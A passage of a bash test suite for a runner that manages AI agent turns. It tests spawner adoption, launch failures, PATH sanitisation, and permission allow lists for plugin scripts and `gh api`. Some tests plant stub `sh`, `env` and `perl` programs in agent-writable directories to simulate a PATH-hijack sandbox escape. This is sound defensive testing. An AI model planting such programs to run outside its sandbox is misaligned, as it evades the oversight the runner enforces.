while [ -n "$(pgrep -f "$tmp/bin/agy" 2>/dev/null)" ] && [ "$i" -lt 100 ]; do sleep 0.1; i=$((i + 1)); done
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record "0|$((n0 + 2))" 'and once it ends, the next wake takes the conversation over' "$?|$(turns)"
release "$((n0 + 2))"
settled "$h" "$(rec "$h" '.turns')"
# A pid another process took since (a reboot) holds nothing: another
# handle's runner, or an agy younger than the file that names it.
bash -c 'exec -a "bash /x/agy-runner.sh turn agy-00000000" sleep 30' &
other=$!
mkdir "$state/$h/lock"
echo "$other" >"$state/$h/lock/pid"
sleep 0.5
record false "another handle's runner at the lock's pid: not running" "$(bash "$runner" status "$h" | jq '.running')"
kill "$other" 2>/dev/null
echo 999999 >"$state/$h/lock/pid"
bash -c 'exec -a agy-fake sleep 30' &
other=$!
echo "$other" >"$state/$h/lock/agy-pid"
touch -t 202001010000 "$state/$h/lock/agy-pid"
sleep 0.5
record false 'an agy younger than the file naming its pid: not running' "$(bash "$runner" status "$h" | jq '.running')"
n0=$(turns)
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record "0|$((n0 + 1))" 'so the next wake takes the conversation over' "$?|$(turns)"
kill "$other" 2>/dev/null
release "$((n0 + 1))"
settled "$h" "$(rec "$h" '.turns')"

# status: an unreadable record fails the listing (exit 1), and is listed so.
# adopt: a new spawner takes a session over, and its turn ends wake that one.
reset
h=$(launch --spawner "$SID")
release 1
settled "$h" 1
SID2=bbbbbbbb-1111-2222-3333-444444444444
out=$(CLAUDE_CONFIG_DIR=$tmp/root2 CLAUDE_CODE_SESSION_ID=$SID2 bash "$runner" adopt "$h")
record "0|$h|$SID2|$tmp/root2" 'adopt: the calling session, with its root, becomes the spawner' \
	"$?|$out|$(rec "$h" '"\(.spawner.session_id)|\(.spawner.config_dir)"')"
record 1 'adopt: a --spawner that is not a session id' "$(bash "$runner" adopt "$h" --spawner nope >/dev/null; echo $?)"
# A spawner other than the caller isn't in the caller's root: the default
# one, or --spawner-root's.
CLAUDE_CONFIG_DIR=$tmp/root2 CLAUDE_CODE_SESSION_ID=$SID2 bash "$runner" adopt "$h" --spawner "$SID" >/dev/null
record "0|$SID|null" "adopt --spawner naming another session: the default root, not the caller's" \
	"$?|$(rec "$h" '"\(.spawner.session_id)|\(.spawner.config_dir)"')"
mkdir -p "$tmp/root3"
CLAUDE_CONFIG_DIR=$tmp/root2 CLAUDE_CODE_SESSION_ID=$SID2 bash "$runner" adopt "$h" --spawner "$SID" --spawner-root "$tmp/root3" >/dev/null
record "0|$SID|$tmp/root3|null" "and with --spawner-root, that root; no PATH for a session not the caller" "$?|$(rec "$h" '"\(.spawner.session_id)|\(.spawner.config_dir)|\(.spawner.path)"')"
CLAUDE_CODE_SESSION_ID=$SID PATH="/adopter/bin:$PATH" bash "$runner" adopt "$h" >/dev/null
record "/adopter/bin:$PATH" "adopt by the spawner itself records its own PATH" "$(rec "$h" '.spawner.path')"
(cd "$tmp" && CLAUDE_CONFIG_DIR=$tmp/root2 CLAUDE_CODE_SESSION_ID=$SID2 bash "$runner" adopt "$h" --spawner "$SID" --spawner-root root3 >/dev/null)
record "$(cd "$tmp/root3" && pwd)" 'a relative --spawner-root is stored absolute (the turn-end wake runs from /)' "$(rec "$h" '.spawner.config_dir')"
record 1 'adopt: a --spawner-root that is not a directory' "$(bash "$runner" adopt "$h" --spawner "$SID" --spawner-root "$tmp/nope" >/dev/null; echo $?)"
CLAUDE_CONFIG_DIR=$tmp/root2 CLAUDE_CODE_SESSION_ID=$SID2 bash "$runner" adopt "$h" >/dev/null
record 1 'adopt: an unknown handle' "$(bash "$runner" adopt agy-00000000 --spawner "$SID" >/dev/null; echo $?)"
record "1|$SID2" 'adopt: a --spawner ending in a newline, and the spawner kept' \
	"$(bash "$runner" adopt "$h" --spawner "$SID"$'\n' >/dev/null; echo $?)|$(rec "$h" '.spawner.session_id')"
record 1 'adopt: a handle ending in a newline' "$(bash "$runner" adopt "$h"$'\n' --spawner "$SID" >/dev/null; echo $?)"
record 1 'known: a handle ending in a newline' "$(bash "$runner" known "$h"$'\n'; echo $?)"
record 69 'deliver: a handle ending in a newline is no handle (69)' "$(printf x | bash "$runner" deliver "$h"$'\n' >/dev/null; echo $?)"
record 1 'status: a handle ending in a newline' "$(bash "$runner" status "$h"$'\n' >/dev/null 2>&1; echo $?)"
: >"$STUB/cli.log"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
release 2
settled "$h" 2
record "wake claude $SID2 --turn-ended antigravity:$h --result ok --pinged none|cfg=$tmp/root2" 'and the next turn end wakes the new spawner, in its root' \
	"$(cut -d'|' -f1,2 "$STUB/cli.log")"
h2=$(launch --spawner "$SID")
release 3
settled "$h2" 1
printf '{"handle": ' >"$state/$h/record.json"
out=$(bash "$runner" status 2>"$tmp/status.err")
record "1|true|1|yes" 'status with an unreadable record: exit 1, listed unreadable beside the good one, said on stderr' \
	"$?|$(jq -r --arg h "$h" '.[] | select(.handle == $h) | .unreadable' <<<"$out")|$(jq -r --arg h "$h2" '[.[] | select(.handle == $h)] | length' <<<"$out")|$(grep -q "$h's launch record can't be read" "$tmp/status.err" && echo yes || echo no)"
record 1 'status <handle> for an unreadable record: exit 1' "$(bash "$runner" status "$h" >/dev/null; echo $?)"
out=$(printf 'wake' | bash "$runner" deliver "$h")
record "1|its launch record can't be read" 'deliver to it: a failure, retried, never read as gone (69)' "$?|$out"

# A first turn that ran but never showed a conversation id: nothing to resume
# (69), now or later, so the launch fails, and its record says so.
reset
: >"$STUB/agy.noinit"
: >"$STUB/release.1"
out=$(launch --spawner "$SID")
record 1 'a first turn that ran with no init (exit 0): the launch fails' "$?"
h=${out#failed: }
h=${h%%:*}
record yes 'saying why, with the handle' "$([[ $out == "failed: agy-"*'without showing a conversation id'* ]] && echo yes || echo no)"
settled "$h" 1
record string 'and its launch record says it never started' "$(rec "$h" '.launch_failed | type')"
rm -f "$STUB/agy.noinit"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "69|no conversation to resume: its first turn never showed one" 'then a deliver: 69' "$?|$out"
# An init whose id the runner can't use: the launch fails at once, and the
# turn is stopped, its agy with it.
reset
: >"$STUB/agy.badid"
out=$(launch --spawner "$SID")
record 1 "a first turn whose init has no usable id: the launch fails" "$?"
h=${out#failed: }
h=${h%%:*}
record yes 'saying why' "$([[ $out == "failed: agy-"*'no conversation id the runner can use'* ]] && echo yes || echo no)"
i=0
while [ -n "$(pgrep -f "$tmp/bin/agy" 2>/dev/null)" ] && [ "$i" -lt 100 ]; do sleep 0.1; i=$((i + 1)); done
record "no|string" 'its agy stopped, and the record says the launch failed' \
	"$([ -n "$(pgrep -f "$tmp/bin/agy" 2>/dev/null)" ] && echo yes || echo no)|$(rec "$h" '.launch_failed | type')"
rm -f "$STUB/agy.badid"
# A slow first turn counts as started at launch; if it then ends without an
# id, the turn's end marks the launch failed.
reset
: >"$STUB/agy.noinit"
h=$(PR_NOTIFIER_AGY_START_WAIT=1 launch --spawner "$SID")
record 0 'a first turn slower than the wait: launched' "$?"
release 1
settled "$h" 1
record string "and once it ends with no id, its record says the launch failed" "$(rec "$h" '.launch_failed | type')"
rm -f "$STUB/agy.noinit"

# No spawner: a pending wake goes to a check.
reset
h=$(launch)
printf 'a wake' | bash "$runner" deliver "$h" >/dev/null
release 1
settled "$h" 1
record 'none|check|<unset>' 'no spawner: no turn-end wake, and a pending wake goes to a check' \
	"$(rec "$h" '.last.spawner_wake')|$(cut -d'|' -f1 "$STUB/cli.log")|$(sed 's/.*cfg=\([^|]*\)|.*/\1/' "$STUB/cli.log")"

# The PATH it launched with (#398): every turn runs under it, then any of its
# caller's entries it lacks, so a turn a check starts, with no spawner alive,
# runs as the first one did, not under the launchd job's PATH. These tests
# set every PATH from a fixed base (/usr/bin, /bin and jq's directory, which
# must not be a temporary one) rather than the caller's, so no entry of the
# caller's can make them pass or fail. Only directories count, so the
# entries only one caller has are system directories, on macOS and Linux
# alike, that the base lacks, and never under the scratch directory, which
# is a temporary one. launch records each entry as written; a turn runs
# under each one's real path.
raw() { # raw <PATH>: its absolute directories, each once, as written: what launch records
	printf '%s' "$1" | awk -v RS=: '/^\// && !seen[$0]++' | while IFS= read -r e; do [ -d "$e" ] && printf '%s\n' "$e"; done | paste -sd: -
}
real() { # real <PATH>: its absolute directories by real path, each once: a turn's PATH
	printf '%s' "$1" | awk -v RS=: '/^\//' | while IFS= read -r e; do [ -d "$e" ] && (cd -P "$e" && /bin/pwd -P); done | awk '!seen[$0]++' | paste -sd: -
}
agy_path() { sed -n 's/^PATH=//p' "$STUB/agy.env.$1"; } # agy_path <n>: the nth turn's PATH
base=/usr/bin:/bin
jqd=$(dirname "$(command -v jq)")
case :$base: in *":$jqd:"*) ;; *) base=$base:$jqd ;; esac
lp=/usr/share # an entry only the launching session has
jp=/etc       # and one only a later turn's caller has
reset
h=$(PATH="$lp:/no/such/dir:$base" launch)
record "$(raw "$lp:$base")" 'launch records the launching PATH, its directories alone, as written' "$(rec "$h" '.path')"
record "$(real "$lp:$base")" 'and the first turn runs under it, each directory by its real path' "$(agy_path 1)"
release 1
settled "$h" 1
printf 'a wake' | PATH="$jp:/usr/bin:/bin:relative/bin:$base" bash "$runner" deliver "$h" >/dev/null
record "$(real "$lp:$base:$jp")" "a later turn's caller (a check, say): its new absolute entries come after" "$(agy_path 2)"
release 2
settled "$h" 2
jq 'del(.path)' "$state/$h/record.json" >"$tmp/rec" && mv "$tmp/rec" "$state/$h/record.json"
printf 'a wake' | PATH="$jp:/tmp:$base" bash "$runner" deliver "$h" >/dev/null
record "$(real "$jp:$base")" 'a launch record from before #398, with no PATH: the caller'"'"'s, less the same entries' "$(agy_path 3)"
release 3
settled "$h" 3
# Less each entry a turn could write to (#398's self-review): one under its
# launch directory or a temporary one, where a program a turn left would run
# in place of a rule-allowed one on every later turn. On macOS, whose scratch
# directory is under /var/folders, the launch directory's rule alone catches
# $ws/bin, and TMPDIR's alone $tmp/t/z; on Linux, whose scratch directory is
# under /tmp, /tmp's rule catches both as well.
reset
mkdir -p "$ws/bin" "$tmp/t/z"
h=$(TMPDIR=$tmp/t/ PATH="$ws/bin:/tmp:/private/tmp:$tmp/t/z:/var/tmp:$lp:$base" launch)
record "$(raw "$lp:$base")" 'launch records none of its directory'"'"'s entries, nor a temporary directory'"'"'s' "$(rec "$h" '.path')"
release 1
settled "$h" 1
printf 'a wake' | PATH="$jp:$base" bash "$runner" deliver "$h" >/dev/null
record "$(real "$lp:$base:$jp")" 'so a later turn a check starts runs under none of them' "$(agy_path 2)"
release 2
settled "$h" 2
# Nor does a turn its caller's (the push's security review): a spawner's wake
# would bring back an entry its launch left out.
printf 'a wake' | PATH="$ws/bin:/tmp:$jp:$base" bash "$runner" deliver "$h" >/dev/null
record "$(real "$lp:$base:$jp")" 'a later turn runs under none of its caller'"'"'s either' "$(agy_path 3)"
release 3
settled "$h" 3
# And the runner's own sh and env, which start in the turn's directory under
# the caller's PATH, are never looked up there (the push's local review): a
# turn that left them in an entry of the caller's it writes would have them
# run outside the sandbox.
for f in sh env; do
	printf '#!/bin/sh\n: >"%s"\n' "$tmp/planted-$f" >"$ws/bin/$f"
	chmod +x "$ws/bin/$f"
done
printf 'a wake' | PATH="$ws/bin:$jp:$base" bash "$runner" deliver "$h" >/dev/null
started 4
record 'no|no|yes' 'the runner runs no sh or env from an entry a turn writes, and the turn still runs' \
	"$([ -e "$tmp/planted-sh" ] && echo yes || echo no)|$([ -e "$tmp/planted-env" ] && echo yes || echo no)|$([ -e "$STUB/agy.env.4" ] && echo yes || echo no)"
release 4
settled "$h" 4
rm -f "$ws/bin/sh" "$ws/bin/env"
# Checked by real path too, so a .., a symlink or a spelling can't carry one
# past it. The symlink to the launch directory is caught by its real path
# alone on macOS; on Linux /tmp's rule catches it as well. The .. is caught
# by its real path alone on both. /VAR/TMP is /var/tmp on macOS's
# case-insensitive disk, where only /bin/pwd's real path names it so (bash's
# pwd -P keeps the case given); on Linux it names nothing.
reset
mkdir -p "$ws/bin" "$tmp/t"
ln -s "$ws" "$tmp/link"
h=$(TMPDIR=$tmp/t PATH="$tmp/link/bin:$lp/../../tmp:/VAR/TMP:$lp:$base" launch)
record "$(raw "$lp:$base")" 'launch records no entry whose real path is its directory or a temporary one' "$(rec "$h" '.path')"
release 1
settled "$h" 1
rm -f "$tmp/link"
# And a turn runs under each entry's real path, not as written (the push's
# local review): a spelling that passes through a place a turn writes, such
# as a symlink there, could be repointed by the turn while it runs. Each of
# these resolves to /usr/share, so the turn names it once, as that. On
# macOS, $tmp/chain passes through $TMPDIR's symlink $tmp/t/stage, and
# /USR/SHARE is another case; on Linux /tmp's rule drops the first and the
# second names nothing. /usr//share is kept as written on both.
ln -s /usr/share "$tmp/t/stage"
ln -s "$tmp/t/stage" "$tmp/chain"
printf 'a wake' | TMPDIR=$tmp/t PATH="$tmp/chain:/usr//share:/USR/SHARE:$jp:$base" bash "$runner" deliver "$h" >/dev/null
record "$(real "$lp:$base:$jp")" 'a turn names each entry by its real path, once' "$(agy_path 2)"
release 2
settled "$h" 2
rm -f "$tmp/chain" "$tmp/t/stage"
# A turn with no entry left is refused before it starts (the push's code
# review): an empty PATH would have its exec search its directory, which a
# turn writes, so a perl left there would run. Its caller's PATH here is
# only a temporary directory holding the tools the runner needs. So is one
# whose temporary directory is the root, as given or through a symlink (the
# push's local review), since every directory is under it.
mkdir -p "$tmp/tools"
ln -sf /bin/* /usr/bin/* "$(command -v jq)" "$tmp/tools/" 2>/dev/null
printf '#!/bin/sh\n: >"%s"\n' "$tmp/planted-ran" >"$ws/perl"
chmod +x "$ws/perl"
jq '.path = ""' "$state/$h/record.json" >"$tmp/rec" && mv "$tmp/rec" "$state/$h/record.json"
printf 'a wake' | TMPDIR=$tmp/ PATH=$tmp/tools bash "$runner" turn "$h" >/dev/null 2>&1
rc=$?
record '1|1|no|no' 'a turn with no PATH entry left is refused, and runs nothing from its directory' \
	"$rc|$(grep -c 'turn-refused reason=no-safe-path' "$state/$h/runner.log")|$([ -e "$tmp/planted-ran" ] && echo yes || echo no)|$([ -e "$STUB/agy.env.3" ] && echo yes || echo no)"
rm -rf "$tmp/tools" "$ws/perl"
ln -s / "$tmp/rootlink"
printf 'a wake' | TMPDIR=/ PATH="$lp:$base" bash "$runner" turn "$h" >/dev/null 2>&1
rc=$?
printf 'a wake' | TMPDIR=$tmp/rootlink PATH="$lp:$base" bash "$runner" turn "$h" >/dev/null 2>&1
rc2=$?
record '1|1|3|no' 'and one whose temporary directory is the root, or a symlink to it' \
	"$rc|$rc2|$(grep -c 'turn-refused reason=no-safe-path' "$state/$h/runner.log")|$([ -e "$STUB/agy.env.3" ] && echo yes || echo no)"
rm -f "$tmp/rootlink"

# --- a turn print mode cut off (#418) -----------------------------------------------

reset
h=$(launch --spawner "$SID")
: >"$STUB/agy.denied"
release 1
settled "$h" 1
rm -f "$STUB/agy.denied"
record 'cutoff|0|1' 'exit 0 with a denied action in the result event: cutoff, not ok' "$(rec "$h" '"\(.last.result)|\(.last.rc)|\(.last.denied)"')"
record "wake claude $SID --turn-ended antigravity:$h --result cutoff --pinged none" 'and the turn-end wake says so' "$(cut -d'|' -f1 "$STUB/cli.log")"
: >"$STUB/agy.text-denied"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
release 2
settled "$h" 2
rm -f "$STUB/agy.text-denied"
record 'ok|0' "a response that only mentions the field, with denied_actions null: ok" "$(rec "$h" '"\(.last.result)|\(.last.denied)"')"
record no 'and still no message content kept' "$(grep -rq -e SECRET-RESPONSE-TEXT -e 'denied_actions' "$state" && echo yes || echo no)"

# --- the workflow's own scripts (#417) -------------------------------------------------

reset
mkdir -p "$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/scripts" "$ws/.agents/plugins/ticket-workflow/scripts" "$tmp/tw2/scripts"
echo 'echo role-marker' >"$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/scripts/role-marker.sh"
echo 'echo role-marker' >"$tmp/tw2/scripts/role-marker.sh"
: >"$ws/.agents/plugins/ticket-workflow/scripts/pr-wait.sh"
: >"$tmp/tw2/scripts/owner-review.sh"
: >"$tmp/tw2/scripts/README.md"
mkdir -p "$tmp/tw2/.claude-plugin"
echo '{"version":"0.49.0"}' >"$tmp/tw2/.claude-plugin/plugin.json"
echo '{"version":"0.49.0"}' >"$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/plugin.json"
h=$(CLAUDE_TICKET_WORKFLOW_ROOT=$tmp/tw2 launch --spawner "$SID")
record 'match|0' "agy's install at the current version: the launch says nothing" "$(rec "$h" '.plugin.state')|$(grep -c '' "$tmp/launch.err")"
allow=$(sed 's/.*--settings //' "$STUB/agy.args.1" | jq -c '.permissions.allow')
record 'yes|no|yes|no' "a rule for each script in agy's install and the spawner's copy, none for the workspace's (the agent writes there unreviewed), none for other files" \
	"$(jq -r --arg r "command(bash $PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/scripts/role-marker.sh)" 'index($r) != null' <<<"$allow" | sed 's/true/yes/;s/false/no/')|$(jq -r --arg r "command(bash $ws/.agents/plugins/ticket-workflow/scripts/pr-wait.sh)" 'index($r) != null' <<<"$allow" | sed 's/true/yes/;s/false/no/')|$(jq -r --arg r "command(bash $tmp/tw2/scripts/owner-review.sh)" 'index($r) != null' <<<"$allow" | sed 's/true/yes/;s/false/no/')|$(jq -r 'any(.[]; test("README"))' <<<"$allow" | sed 's/true/yes/;s/false/no/')"
record "$DEFAULT_ALLOW" 'and the record keeps only its own list: the script rules are built each turn' "$(rec "$h" '.allow | tojson')"
release 1
settled "$h" 1
: >"$tmp/tw2/scripts/handback-header.sh"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record yes "a script added since launch gets its rule on the next turn" \
	"$(sed 's/.*--settings //' "$STUB/agy.args.2" | jq -r --arg r "command(bash $tmp/tw2/scripts/handback-header.sh)" '.permissions.allow | index($r) != null' | sed 's/true/yes/;s/false/no/')"
release 2
settled "$h" 2
echo '{"version":"0.48.0"}' >"$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/plugin.json"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
allow=$(sed 's/.*--settings //' "$STUB/agy.args.3" | jq -c '.permissions.allow')
record 'no|yes' "an install that isn't the current version isn't the copy to run: its scripts lose their rules on the next turn, and the spawner's copy keeps its own" \
	"$(jq -r --arg r "command(bash $PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/scripts/role-marker.sh)" 'index($r) != null' <<<"$allow" | sed 's/true/yes/;s/false/no/')|$(jq -r --arg r "command(bash $tmp/tw2/scripts/owner-review.sh)" 'index($r) != null' <<<"$allow" | sed 's/true/yes/;s/false/no/')"
release 3
settled "$h" 3
rm -f "$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/plugin.json"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record no "nor does one with no version: unknown isn't current" \
	"$(sed 's/.*--settings //' "$STUB/agy.args.4" | jq -r --arg r "command(bash $PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/scripts/role-marker.sh)" '.permissions.allow | index($r) != null' | sed 's/true/yes/;s/false/no/')"
release 4
settled "$h" 4
# The current version, but a script that isn't the current copy's (a folder
# placed by hand, an install from a branch that didn't bump it): modified,
# never provably the current copy, so no rules.
echo '{"version":"0.49.0"}' >"$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/plugin.json"
echo 'echo something else' >"$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/scripts/role-marker.sh"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record 'modified|["role-marker.sh"]|no' "the current version with a script that differs: modified, the script named, and no rules" \
	"$(rec "$h" '"\(.plugin.state)|\(.plugin.differs | tojson)"')|$(sed 's/.*--settings //' "$STUB/agy.args.5" | jq -r --arg r "command(bash $PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/scripts/role-marker.sh)" '.permissions.allow | index($r) != null' | sed 's/true/yes/;s/false/no/')"
release 5
settled "$h" 5
echo 'echo role-marker' >"$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/scripts/role-marker.sh"
: >"$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/scripts/extra.sh"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record 'modified|["extra.sh"]|no' "and one with a script the current copy has no such file for: modified too" \
	"$(rec "$h" '"\(.plugin.state)|\(.plugin.differs | tojson)"')|$(sed 's/.*--settings //' "$STUB/agy.args.6" | jq -r --arg r "command(bash $PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/scripts/role-marker.sh)" '.permissions.allow | index($r) != null' | sed 's/true/yes/;s/false/no/')"
release 6
settled "$h" 6
# A copy under the launch directory (its own checkout, plugin_root's
# fallback) is the agent's to write: no rules, however it is named.
reset
mkdir -p "$ws/plugins/ticket-workflow/scripts" "$ws/plugins/ticket-workflow/.claude-plugin"
: >"$ws/plugins/ticket-workflow/scripts/role-marker.sh"
echo '{"version":"0.49.0"}' >"$ws/plugins/ticket-workflow/.claude-plugin/plugin.json"
h=$(launch --spawner "$SID")
record "$ws/plugins/ticket-workflow|no" "the launch directory's own checkout: the plugin check reads it, the allow list doesn't" \
	"$(rec "$h" '.plugin_root')|$(sed 's/.*--settings //' "$STUB/agy.args.1" | jq -r 'any(.permissions.allow[]; test("role-marker"))' | sed 's/true/yes/;s/false/no/')"
release 1
settled "$h" 1

# --- the installed plugin ------------------------------------------------------------

reset
mkdir -p "$ws/plugins/ticket-workflow/.claude-plugin"
echo '{"name":"ticket-workflow","version":"0.49.0"}' >"$ws/plugins/ticket-workflow/.claude-plugin/plugin.json"
h=$(launch)
record 'not-installed|null|0.49.0' "not installed in agy's config: said so, beside the launch directory's own version" \
	"$(rec "$h" '"\(.plugin.state)|\(.plugin.installed)|\(.plugin.current)"')"
record yes "and the launch goes ahead, and says so on stderr" \
	"$(grep -q 'agy has no ticket-workflow installed' "$tmp/launch.err" && echo yes || echo no)"
release 1
settled "$h" 1
mkdir -p "$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow"
echo '{"name":"ticket-workflow","version":"0.48.0"}' >"$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/plugin.json"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
release 2
settled "$h" 2
record 'mismatch|0.48.0|0.49.0' 'an older install: a mismatch, checked again each turn' \
	"$(rec "$h" '"\(.plugin.state)|\(.plugin.installed)|\(.plugin.current)"')"
echo '{"name":"ticket-workflow"}' >"$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/plugin.json"
mkdir -p "$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/.claude-plugin"
echo '{"name":"ticket-workflow","version":"0.49.0"}' >"$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/.claude-plugin/plugin.json"
mkdir -p "$tmp/tw/.claude-plugin"
echo '{"name":"ticket-workflow","version":"0.49.0"}' >"$tmp/tw/.claude-plugin/plugin.json"
h=$(CLAUDE_TICKET_WORKFLOW_ROOT=$tmp/tw launch)
record "match|$tmp/tw" "the spawner's own copy is the current one; a converted install's Claude manifest is read" \
	"$(rec "$h" '"\(.plugin.state)|\(.plugin_root)"')"
release 3
settled "$h" 1
rm -f "$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/.claude-plugin/plugin.json"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
release 4
settled "$h" 2
record 'unknown|unknown' 'an install with no version anywhere: unknown' "$(rec "$h" '"\(.plugin.state)|\(.plugin.installed)"')"
echo '{"name":"ticket-workflow","version":"0.48.0"}' >"$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow/plugin.json"
h=$(CLAUDE_TICKET_WORKFLOW_ROOT=$tmp/tw launch)
record 'mismatch|false|yes' "a launch with an older install goes ahead, and says what that install still does and what it loses; no plugins.json" \
	"$(rec "$h" '"\(.plugin.state)|\(.plugin.plugins_json)"')|$(grep -q "installed ticket-workflow is 0.48.0, the current one 0.49.0 (mismatch), so its turns run that install's skills and hooks, and its scripts get no allow rule" "$tmp/launch.err" && echo yes || echo no)"
release 5
settled "$h" 1
# A copy registered through a plugins.json in agy's plugins directory is
# loaded but neither listed nor in the folder this check reads (#400's live
# run): not-installed, with the plugins.json noted in the record and the
# warning, and no rules for anything but the spawner's copy.
rm -rf "$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow"
echo '{}' >"$PR_NOTIFIER_AGY_CONFIG/plugins/plugins.json"
h=$(CLAUDE_TICKET_WORKFLOW_ROOT=$tmp/tw launch)
record 'not-installed|true|yes' "a plugins.json and no folder: not-installed, the plugins.json noted, and the launch says what it may load" \
	"$(rec "$h" '"\(.plugin.state)|\(.plugin.plugins_json)"')|$(grep -q "a plugins.json there may register one elsewhere, which agy loads and this check can't see" "$tmp/launch.err" && echo yes || echo no)"
record '[]' 'no global rule files: none recorded' "$(rec "$h" '.global_rules | tojson')"
release 6
settled "$h" 1
# agy's global rule files, which steer every turn: the record names the ones
# there, by path, and never holds what they say. Another name under
# config/rules isn't one agy loads.
g=$(dirname "$PR_NOTIFIER_AGY_CONFIG")
mkdir -p "$PR_NOTIFIER_AGY_CONFIG/rules"
echo 'RULE-TEXT-ONE' >"$g/AGENTS.md"
echo 'RULE-TEXT-TWO' >"$PR_NOTIFIER_AGY_CONFIG/rules/AGENTS.md"
echo 'RULE-TEXT-THREE' >"$PR_NOTIFIER_AGY_CONFIG/rules/other.md"
h=$(CLAUDE_TICKET_WORKFLOW_ROOT=$tmp/tw launch)
record "[\"$g/AGENTS.md\",\"$PR_NOTIFIER_AGY_CONFIG/rules/AGENTS.md\"]|0|no" \
	"global rule files: the two agy loads are named, by path only; no warning; none of their text kept" \
	"$(rec "$h" '.global_rules | tojson')|$(grep -c 'AGENTS' "$tmp/launch.err")|$(grep -rq 'RULE-TEXT' "$state" && echo yes || echo no)"
release 7
settled "$h" 1
rm -f "$g/AGENTS.md" "$PR_NOTIFIER_AGY_CONFIG/rules/AGENTS.md" "$PR_NOTIFIER_AGY_CONFIG/rules/other.md"

# --- the gh api guard (#447's contract, the owner's decision on #408) -----------------

# A turn gets command(gh api) only when agy's installed ticket-workflow reads
# match and its root hooks.json parses, has a gh-api-guard object that isn't
# disabled and has PreToolUse handlers, and is byte-identical to the current
# copy's. Every other state runs the turn without it, and says which.
reset
tw=$tmp/twg
mkdir -p "$tw/.claude-plugin" "$tw/scripts"
echo '{"version":"0.60.0"}' >"$tw/.claude-plugin/plugin.json"
rm -f "$tw/hooks.json"
inst=$PR_NOTIFIER_AGY_CONFIG/plugins/ticket-workflow
gh_api() { sed 's/.*--settings //' "$STUB/agy.args.$1" | jq -r '.permissions.allow | index("command(gh api)") != null' | sed 's/true/yes/;s/false/no/'; }
next_turn() { printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null; }
h=$(CLAUDE_TICKET_WORKFLOW_ROOT=$tw launch)
record "no-install|no" 'no install in agy: no gh api' "$(rec "$h" '.plugin.gh_guard')|$(gh_api 1)"
release 1
settled "$h" 1
mkdir -p "$inst/scripts"
echo '{"version":"0.59.0"}' >"$inst/plugin.json"
next_turn
record "not-match|no" 'an install at another version: no gh api' "$(rec "$h" '.plugin.gh_guard')|$(gh_api 2)"
release 2
settled "$h" 2
echo '{"version":"0.60.0"}' >"$inst/plugin.json"
next_turn
record "unparsed|no" 'the current version with no hooks.json: unparsed (#447: missing or not an object), no gh api' "$(rec "$h" '.plugin.gh_guard')|$(gh_api 3)"
release 3
settled "$h" 3
echo '{' >"$inst/hooks.json"
next_turn
record "unparsed|no" "a hooks.json that doesn't parse: no gh api" "$(rec "$h" '.plugin.gh_guard')|$(gh_api 4)"
release 4
settled "$h" 4
echo '{"other":{"PreToolUse":[{"command":"true"}]}}' >"$inst/hooks.json"
next_turn
record "no-guard|no" 'a hooks.json without gh-api-guard: no gh api' "$(rec "$h" '.plugin.gh_guard')|$(gh_api 5)"
release 5
settled "$h" 5
echo '{"gh-api-guard":{"enabled":false,"PreToolUse":[{"command":"true"}]}}' >"$inst/hooks.json"
next_turn
record "no-guard|no" 'a disabled guard: no gh api' "$(rec "$h" '.plugin.gh_guard')|$(gh_api 6)"
release 6
settled "$h" 6
echo '{"gh-api-guard":{"PreToolUse":[{"matcher":"run_command","hooks":[{"type":"command","command":"true"}]}]}}' >"$inst/hooks.json"
next_turn
record "stale|no" "a guard the current copy doesn't have: no gh api" "$(rec "$h" '.plugin.gh_guard')|$(gh_api 7)"
release 7
settled "$h" 7
cp "$inst/hooks.json" "$tw/hooks.json"
next_turn
record "current|yes" "the current copy's own guard: gh api granted for the turn" "$(rec "$h" '.plugin.gh_guard')|$(gh_api 8)"
record no 'and never into the record, which keeps only its own list' "$(rec "$h" '.allow | index("command(gh api)") != null' | sed 's/true/yes/;s/false/no/')"
release 8
